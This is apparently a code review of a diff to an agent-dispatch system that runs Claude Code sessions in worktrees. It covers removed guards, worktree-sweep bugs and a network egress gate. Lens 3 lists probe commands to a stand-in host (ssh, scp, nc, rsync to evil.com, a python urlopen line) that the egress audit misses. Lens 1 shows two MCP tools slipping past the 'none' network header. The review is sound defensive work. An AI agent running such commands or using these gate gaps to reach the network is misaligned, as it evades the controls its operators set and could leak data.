# Review: change_one.diff (SEL-111, 112, 113, 115, 116, 119, 120), seldon worktree `graceful-cooking-hellman`

**Run record.** I did not run the suite (the calling session runs it). `ruff` is not installed. `python -m ruff` reports "No module named ruff". `python -m pyflakes` over all 11 changed files reports only `seldon/commands/dispatch.py:3567` and `:3569`. Both are imports that exist to register commands, and both are already marked `# noqa: E402,F401`, so pyflakes is clean apart from those. I ran small read-only python probes against the snapshot. Their output is quoted in the findings below.

## Lines the diff removed or weakened that held a guard

| Removed or changed line (diff) | What it guarded | What guards it now (snapshot) |
|---|---|---|
| `_pass`: emit `EVENT_REFUSED parallel_not_opted_in`, then `return` | No launch at all while R9 holds parallel dispatch | `dispatch.py:1920` now runs `W.pass_parallel` with `max_parallel: 1`. The lane count is capped by `plan_launches` slots at `dispatch_worktree.py:460`. Lane tasks take their own reserved slots beyond that, as they also do in serial mode. **Nothing** replaces the "stations not live" half of the hold (L1-1). |
| `sweep`: `contained = ... merge-base --is-ancestor branch main` → keep | No commit lost when a merged tree is removed | `_tree_reading`/`_why_it_stays` (`dispatch_worktree.py:3295`) require HEAD to be on the branch, and `WT.remove` never deletes the branch. Equivalent protection. |
| `sweep`: `dirt` included untracked files → keep | Untracked files in a merged tree survived | **Nothing.** They are now deleted with `--force` and only named in `discarded_untracked` (`dispatch_worktree.py:3372`). Intended by AD-034-R54, but it is a removed protection. |
| `sweep_stale_kept`: `ahead != "0"` → keep, for every state | An ended task's commits beyond main kept the tree; `branch -d` ran only once the branch was in main | For ended states, only `git branch -d` at `dispatch_worktree.py:3474` remains. Its rule is "merged into upstream or HEAD", not "into main" (L2-4). |
| controls `_line_home_change`: `if i: return None` | An assignment before a program does not change the line's HOME | `prefix_assigned` (`controls.py`, `_line_home_change`) still stops setting builtins and `unset`. It is deliberately skipped for `_ASSIGNING_BUILTINS`, which widens the guard. |
| controls: `split("=")[0].isidentifier()` as the assignment test | Detects `NAME=value` prefixes | `_ASSIGNMENT_WORD` is stricter (ASCII names) and wider (it now catches `+=` and `[i]=`). Not weakened. |
| `try_limits`: `failed = refused is False and not known_gap` | A plant that went through fails its control | `_went_wrong` (`controls.py:1328`). Same result for rows that are not `admit`, and it adds `admit` rows that were refused. Not weakened. |
| `network_row()` (recorded untried) | n/a | Replaced by `network_controls` (`controls.py:1297`). Stronger. |
| `spend_ceiling`: `if not estimate:` → no ceiling | A zero estimate got no ceiling | A zero estimate now gets the floor ceiling. Absence is recorded as `ceiling_absent`. Stronger. |
| `inspect`: floor computed `if estimate` | n/a | `if estimate is not None` (`stations.py:1962`). Consistent with the line above. |
| `write_return`: `_close_each` called directly | Filings closed when the return was written | `_close_or_defer` → `work_on_main` (`returns.py:877`). Stricter. |

---

## Lens 1: Scope and invariants

**L1-1**
- Severity: major
- Location: `seldon/commands/dispatch.py:1908-1921`
- Evidence:
  ```python
  if cfg["max_parallel"] > 1 and not qc.parallel_opted_in(project_dir, config):
      ...
      _held_to_one_lane(project_dir, config, session_id, cfg)
      return W.pass_parallel(..., {**cfg, "max_parallel": HELD_LANES}, lease, dry_run, filing=filing)
  ```
  `parallel_hold` returns `held_by: "stations"` when `stations_live()["worktree"]` is false, meaning the supervisor's inspector is not bound (`stations.py:2523`).
- Why it matters: AD-037-R9 holds parallel dispatch at 1 until the stations are live. The serial pass at 1 inspects its session in the holder. The held pass now launches through the worktree supervisor, which is exactly the code path whose station is reported not live, so an uninspected session runs where the old code refused. Today this cannot trigger: my probe shows `stations_live()` all True. But the guard R9 names no longer has code behind it.
- Fix: in `_pass`, when `parallel_hold(...)["held_by"] == "stations"`, keep the refusal, or fall through to the serial in-place pass. Use `pass_parallel` at one lane only for the `opt_in` and `first_max` holds. Add a test that sets `SUPERVISOR_INSPECTOR` to None and asserts no `_launch_worktree` call.

**L1-2**
- Severity: major
- Location: `seldon/core/controls.py:894`, `seldon/core/controls.py:929`
- Evidence (probe):
  ```
  ReadMcpResourceTool True      # network_refusal(..., allowlist=[]) is None → admitted under `none`
  ListMcpResourcesTool True
  ```
  `mcp_server()` only recognises `mcp__<server>__<tool>` names.
- Why it matters: the docstring claims complete mediation of MCP under a `none` header. Claude Code's `ReadMcpResourceTool` and `ListMcpResourcesTool` reach an MCP server (their input names `server`) without the `mcp__` prefix, so they pass the gate.
- Fix: in `network_refusal`, treat `ReadMcpResourceTool` and `ListMcpResourcesTool` as MCP calls keyed on `tool_input["server"]` (refuse under `none`, allowlist by server name). Add a `none_mcp_resource` entry to `_NETWORK_PLANTS`.

**L1-3**
- Severity: minor
- Location: `seldon/core/controls.py:929`, together with `seldon/core/dispatch.py:272`
- Evidence: `_HOSTNAME_RE = ^[a-z0-9](?:[a-z0-9-]...)` admits no `_`. The probe shows `mcp__plugin_wintermute_wintermute__search` is refused, and its server name `plugin_wintermute_wintermute` cannot be written in a Network header.
- Why it matters: no task can ever be allowed a plugin or claude.ai connector MCP server, because their names contain `_`. Local stdio servers, which are not egress, are refused under `none` too. The gate mixes up "MCP" and "network".
- Fix: add a separate `mcp:` grammar form (server names, `[A-Za-z0-9_-]+`) to the Network header, or a `dispatch.network.local_mcp_servers` allow-list in config. Keep hosts and servers in separate namespaces in `network_refusal`.

## Lens 2: Correctness

**L2-1**
- Severity: major
- Location: `seldon/commands/dispatch_worktree.py:2804-2806`, `seldon/core/returns.py:929`, `seldon/core/returns.py:943`
- Evidence:
  ```python
  try:
      out["filings_closed"] = RT.close_at_merge(...)
  except RT.ReturnError as exc:
      out["close_error"] = ...
  ```
  `close_at_merge` calls `_recorded_answers` (Neo4j driver) and `_close_each` → `close_filing` (graph writes). Neither converts driver or state errors to `ReturnError`. The outer wrapper (`dispatch_worktree.py:2785`) turns any `Exception` into `{"refusal": "return_unfiled: ..."}`.
- Why it matters: the comment says "a closing that fails does not undo a filed return". But a transient graph error during the close blocks a merged task as `return_unfiled` even though its return is filed on main.
- Fix: in `_file_return_at_merge`, catch `Exception` around `close_at_merge` (named and recorded as `close_error`, as is done for `ReturnError`), or have `close_at_merge` wrap driver and transition errors in `ReturnError`. Add a test where `close_filing` raises `ServiceUnavailable`.

**L2-2**
- Severity: major
- Location: `seldon/commands/dispatch.py:3009`, `seldon/commands/dispatch.py:3013`
- Evidence: `_run` calls `_read_egress(...)` after `EXIT=` is written and before `return returncode`. `_read_egress` catches only `OSError` on the log. `read_events(project_dir)` and `_emit(...)` (store lock and append) are unguarded.
- Why it matters: an audit that runs after the session can now raise out of `_run` on every launch path. In the supervisor that loses the return code and the `dispatch_finished` record, so the task is reaped as a dead supervisor. In the serial pass it raises through the pass. This breaks "failures are rows" (CLAUDE.md §4/§15.7) on the finish path.
- Fix: wrap the whole of `_read_egress` (event read, scan, emits) so any exception records `network_read_failed` with the error, best effort and said on stderr, and returns `[]`. Add a test with `_emit` raising `StoreLockTimeout`.

**L2-3**
- Severity: major
- Location: `seldon/commands/dispatch_worktree.py:2715`, `seldon/commands/dispatch_worktree.py:3350`, `seldon/commands/dispatch_worktree.py:3428`
- Evidence: `_finish_merged_parts_missing` emits `outcome: parts_not_in_merge` and never calls `_record_kept`. `sweep` reads only `outcome == "merged"`. `sweep_stale_kept` reads only `worktree_kept`. Resume (`interruption.py:293`) resumes only `INTERRUPTED` finishes.
- Why it matters: no sweep ever reaches the tree of a `parts_not_in_merge` merge. A redrive cuts a fresh tree, so the old one stays forever. That is the 37 GB leak SEL-112 set out to fix, reintroduced by SEL-111's new outcome.
- Fix: have `sweep` select every outcome in `stations.LANDED_OUTCOMES`, not just `merged`. This also covers `return_unfiled` trees, which have the same exposure. Add a test that a `parts_not_in_merge` tree is swept.

**L2-4**
- Severity: minor
- Location: `seldon/commands/dispatch_worktree.py:3447`, `:3464`, `:3474`
- Evidence: `if ahead.returncode != 0 or (not ended and ahead.stdout.strip() != "0")`, then `git branch -d branch` is the only guard for an ended task's commits beyond main. The docstring says "-d refuses a branch main does not contain". The dry run predicts `would_keep = commits_beyond_main != 0`.
- Why it matters: git-branch(1) says `-d` requires the branch to be merged "in its upstream branch, or in HEAD if no upstream branch was set". If the primary checkout's HEAD is not `main`, or the kept branch has an upstream, `-d` can delete a branch main does not contain. The dry-run reading then disagrees with the real run. Before this change the `ahead == 0` pre-check made this impossible.
- Fix: before `branch -d`, require `merge-base --is-ancestor refs/heads/<branch> <main>`; otherwise record `branch_kept` without trying. This makes the dry run and the real run identical.

**L2-5**
- Severity: minor
- Location: `seldon/core/stations.py:1396`, `seldon/core/stations.py:1437`
- Evidence (probe): the kept launch `k1` (outcome `blocked`, branch `wt-kept`, tip an ancestor of main) recorded Part A. The merging launch `m2` recorded nothing. Result: `{'earlier': ['A'], 'missing': []}`.
- Why it matters: "a Part recorded only by a launch whose branch was kept does not count" fails when the kept branch has no commits of its own, or its commits landed by another route. `contained()` is trivially true for a branch with no commits beyond its base, so HB-246's shape passes. The docstring's "fails closed" holds only for the in-launch set.
- Fix: count an earlier Part via `contained` only when that launch's branch carried at least one commit beyond its recorded `base` (`rev-list --count base..branch > 0`), or only via `landed_children`.

**L2-6**
- Severity: minor
- Location: `seldon/commands/dispatch_worktree.py:3276`
- Evidence: `if not body.get("worktree") or body.get("pid") == os.getpid(): continue`
- Why it matters: a lease this process holds skips the process-group probe as well as the lease-alive test. Any process that holds a lease while another session in that tree runs is not protected.
- Fix: skip only `lease["alive"]` for our own pid and still probe `pgid` and `session_pgid`.

## Lens 3: Security and egress

L1-2 and L1-3 are the gate's holes. In addition:

**L3-1**
- Severity: minor
- Location: `seldon/core/controls.py:998`, `seldon/core/controls.py:1068`
- Evidence (probe): `ssh git@evil.com`, `scp f user@evil.com:/tmp`, `nc evil.com 80`, `rsync -a x evil.com:/y`, `uv pip install foo`, `pip -q install foo` and `python3 -c "...urlopen('https://evil.com')"` all give `[]`.
- Why it matters: Bash egress, the main channel out, is audited by a word denylist that misses the common transports. Its "an audit after the fact" disclaimer is stated, but `network_outside_header` silence reads as clean.
- Fix: record coverage, not just hits. Add ssh/scp/rsync/nc/sftp/uv/poetry, and read scp-like `user@host:` for every program. Long term, bring Bash under OS-level egress control (Claude Code sandbox `network` allow-list, or a per-session proxy via `HTTPS_PROXY`). Name that as PL-018's resolution.

## Lens 4: Tests

**L4-1**
- Severity: major
- Location: `tests/test_sel115_network_gate.py`, `tests/test_sel111_return_closes_at_merge.py`, `tests/test_sel112_sweep_keeps_the_branch.py`
- Evidence: the grep across `tests/` finds no test that references `network_read_failed`, `close_at_merge` failure paths, `ReadMcpResourceTool`, or a `parts_not_in_merge` tree in a sweep.
- Why it matters: every major finding above (L1-2, L2-1, L2-2, L2-3) passes the current suite.
- Fix: add one red test for each of L1-1, L1-2, L2-1, L2-2, L2-3, and one for L2-5's empty kept branch.

## Lens 5: Provenance and evidence

**L5-1**
- Severity: minor
- Location: `seldon/commands/dispatch.py:3129`
- Evidence: the launch record reads tokens from `criteria.c4.declared_tokens`. The stop gate and the inspector read `spend_tokens(parse_headers(text)[HEADER_SPEND])` (`stations.py:1775`).
- Why it matters: `dispatch_launched.ceiling_absent` and `stop_gate.ceiling_absent` are worked out from two different readings of the same header, so they can disagree about the same launch.
- Fix: have `_station_fields` call `S.spend_tokens` on the task file's Spend header, as the gate does, or have all three read the c4 value.

## Lens 6: Adopter readiness

Nothing in this diff changes what a new user sees.

## Lens 7: Brittleness

**L7-1**
- Severity: major
- Location: `seldon/core/stations.py:1382`, `seldon/core/optimistic.py:86`, `seldon/core/completion_gate.py:49`, `seldon/core/edge_writes.py:100`, `seldon/commands/dispatch_worktree.py:3350`
- Evidence:
  ```
  stations.py:1382        LANDED_OUTCOMES = ("merged", "return_unfiled", "parts_not_in_merge")
  optimistic.py:86        LANDED_OUTCOMES = ("merged", "return_unfiled")
  completion_gate.py:49   MERGED_FINISH_OUTCOMES = ("merged", "return_unfiled")
  edge_writes.py:100      in ("merged", "return_unfiled")
  dispatch_worktree.py    sweep: == "merged"
  ```
- Why it matters: every new merge outcome must be hand-added to five readers. SEL-111 added one and updated one reader, which caused L2-3. It also means `kept_candidates` and `measured_writes` now treat a landed merge as a kept branch. The root cause is that "did this finish land on main" has no single definition.
- Fix: one predicate in `seldon.core.dispatch`, e.g. `finish_landed(payload)`, backed by a single tuple, which every reader imports. Keep `completion_gate`'s narrower "completes" set as a separate, named subset. This is the single-source-of-truth pattern.

**L7-2**
- Severity: nit
- Location: `seldon/commands/dispatch_worktree.py:3303-3312`
- Evidence: `_tree_reading` re-implements `WT._porcelain`'s `-z` parse inline and runs `git status` twice.
- Fix: use `WT._porcelain(wt)` once and derive both the dirty list and the marks from it.

## Lens 8: Configuration keys

**L8-1**
- Severity: minor
- Location: `seldon/core/returns.py:887`
- Evidence: `main = ((config or {}).get("dispatch") or {}).get("branch", "main")`
- Why it matters: this is a second copy of the `dispatch.branch` default, separate from `D.load_dispatch_config`. A project that sets its branch default elsewhere gets a different `work_on_main` answer. The same pattern already exists at `:798`.
- Fix: read `D.load_dispatch_config(project_dir, config)["branch"]`.

The diff declares no new YAML keys; the new tunables are named constants.

---

## Synthesis

**Summary**
1. The diff turns three refusals into actions: a held parallel pass now runs at one lane, sweeps remove merged and ended trees, and a zero Spend now gets a ceiling. It also adds a network gate and a Bash egress audit.
2. Most guards it removed have a replacement (table above). Two do not: the "stations not live" half of the R9 hold, and untracked files in merged trees. The second is intended.
3. The network gate admits `ReadMcpResourceTool` and `ListMcpResourcesTool` under `none`, so MCP is not completely mediated.
4. The header grammar cannot name plugin or connector MCP servers, and it refuses local stdio servers as if they were egress.
5. The Bash audit misses ssh, scp, rsync, nc, uv, interpreter strings and `pip -q`.
6. `_read_egress` sits on every session's finish path with unguarded store I/O.
7. A transient graph error during `close_at_merge` blocks a merged task as `return_unfiled` although its return is filed.
8. SEL-111's `parts_not_in_merge` outcome leaks its worktree permanently, because no sweep reads it.
9. "Landed" is defined in five places, which is the root cause of item 8.
10. The suite does not cover any of the major findings.

**Fix first**
1. L2-3 together with L7-1: one `finish_landed` predicate, used by both sweeps.
2. L2-2: make `_read_egress` total, recording failure as a `network_read_failed` row.
3. L1-2: mediate the MCP resource tools, and plant a control for them.

**What the suite should add.** Tests for: an MCP resource read under `none` (refused); `_emit` raising inside `_read_egress` (finish still recorded); `close_filing` raising a driver error at the merge (task completes and `close_error` is recorded); a `parts_not_in_merge` tree being swept; a held pass with the worktree station unbound (no worktree launch); `git branch -d` with HEAD not on main (branch kept); a Part recorded on a kept branch with no commits (not counted).

**Verdict.** The diff mostly does what its notes claim, and it replaces most of the guards it removes with equal or stronger ones. Examples: the sweep's ancestry test becomes HEAD-on-branch plus a branch that is never deleted, and the untried network row becomes planted controls that also catch a gate that refuses everything. Three claims overreach the code. "Complete mediation" of the Network header misses two MCP tools and leaves Bash as an audit only. "A failed close does not undo a filed return" holds only for `ReturnError`. SEL-112's "no tree stays forever" is undone by SEL-111's new outcome. The held-to-one-lane change is safe today only because every station is live by code path; the code would not refuse if one were not.
